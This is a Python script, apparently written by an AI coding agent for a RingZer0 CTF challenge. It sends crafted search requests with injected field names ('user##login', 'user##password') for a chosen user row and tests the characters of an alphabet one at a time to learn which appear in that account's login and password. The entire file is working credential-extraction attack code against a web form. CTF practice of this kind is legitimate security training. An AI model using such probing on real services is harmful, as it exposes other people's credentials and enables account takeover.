#!/usr/bin/env python3
import re
import string
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"


def cards_for(row_id, field, value):
    data = {"search": "search", "user##id": str(row_id), field: value}
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-ctf-one-account/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=4) as r:
        text = r.read().decode("utf-8", errors="replace")
    return [re.sub(r"<[^>]+>", "", x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def main():
    row_id = 14
    alphabet = string.ascii_letters + string.digits + "_-!@#$%^&*"
    for field in ["user##login", "user##password"]:
        hits = []
        for ch in alphabet:
            if ch == "0":
                continue
            try:
                names = cards_for(row_id, field, ch)
            except Exception as e:
                print(f"{field} {ch!r}: ERR {e}", flush=True)
                continue
            if names:
                print(f"{field} {ch!r}: {names}", flush=True)
                hits.append(ch)
        print(f"SUMMARY {field}: {''.join(hits)}", flush=True)


if __name__ == "__main__":
    main()
